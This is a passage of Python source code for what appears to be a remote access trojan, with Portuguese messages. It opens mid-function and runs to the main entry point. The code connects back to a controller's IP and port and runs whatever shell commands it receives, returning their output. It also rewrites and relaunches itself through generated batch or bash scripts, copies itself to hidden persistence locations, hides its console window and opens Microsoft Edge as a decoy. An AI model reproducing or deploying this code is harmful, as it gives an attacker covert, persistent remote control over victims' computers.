                os .getenv ('APPDATA',''),'Microsoft','Windows',f'{PROGRAM_NAME }.py'
            )

            if IS_WINDOWS :
                bat =(
                f'@echo off\r\n'
                f'ping 127.0.0.1 -n 3 > nul\r\n'
                f'move /y "{tmp_path }" "{script_path }"\r\n'
                )
                if os .path .exists (persist_dst )and os .path .abspath (persist_dst )!=os .path .abspath (script_path ):
                    bat +=f'copy /y "{script_path }" "{persist_dst }"\r\n'
                bat +=f'start "" "{launcher }" "{script_path }"\r\n'
                bat_path =os .path .join (script_dir ,"_upd.bat")
                with open (bat_path ,'w')as _f :
                    _f .write (bat )
                subprocess .Popen (
                ['cmd','/c',bat_path ],
                creationflags =subprocess .DETACHED_PROCESS ,
                close_fds =True 
                )
            else :
                hidden_dir =os .path .join (str (Path .home ()),f'.{PROGRAM_NAME .lower ()}')
                persist_dst_linux =os .path .join (hidden_dir ,PROGRAM_NAME .lower ())
                sync_line =(
                    f'cp "{script_path }" "{persist_dst_linux }"\n'
                    if os .path .exists (persist_dst_linux )
                    and os .path .abspath (persist_dst_linux )!=os .path .abspath (script_path )
                    else ''
                )
                sh =(
                f'#!/bin/bash\n'
                f'sleep 2\n'
                f'mv "{tmp_path }" "{script_path }"\n'
                +sync_line +
                f'python3 "{script_path }" &\n'
                )
                sh_path =os .path .join (script_dir ,"_upd.sh")
                with open (sh_path ,'w')as _f :
                    _f .write (sh )
                os .chmod (sh_path ,0o755 )
                subprocess .Popen (['bash',sh_path ])

            os ._exit (0 )

        else :
            p =subprocess .Popen (
            data ,
            shell =True ,
            stdin =subprocess .PIPE ,
            stderr =subprocess .PIPE ,
            stdout =subprocess .PIPE ,
            )
            output =p .stdout .read ()+p .stderr .read ()
            if output :
                c .send (output +b"\n\n")
            else :
                c .send (b"[+] Command Executed\n\n")

    except Exception as e :
        print (f'Erro no CMD: {e }')

def hide_console ():
    if IS_WINDOWS :
        import ctypes
        hwnd =ctypes .windll .kernel32 .GetConsoleWindow ()
        if hwnd :
            ctypes .windll .user32 .ShowWindow (hwnd ,0 )

def _open_edge_decoy ():
    import subprocess
    paths =[
    r'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe',
    r'C:\Program Files\Microsoft\Edge\Application\msedge.exe',
    ]
    for p in paths :
        if os .path .exists (p ):
            subprocess .Popen ([p ],stdout =subprocess .DEVNULL ,stderr =subprocess .DEVNULL )
            return
    try :
        subprocess .Popen (['cmd','/c','start','msedge:'],shell =False ,stdout =subprocess .DEVNULL ,stderr =subprocess .DEVNULL )
    except Exception :
        pass

if __name__ =="__main__":
    hide_console ()
    _open_edge_decoy ()
    try :
    #setup_persistence()

        delay =5 
        while True :
            client =connect (IP ,PORT )
            if client :
                delay =5 
                listen (client )
            delay =min (delay *2 ,60 )
            sleep (delay )

    except KeyboardInterrupt :
        print ('[!] Programa interrompido pelo usuario!')

    except Exception as error :
        print (f'[!] Main connection: {error }')
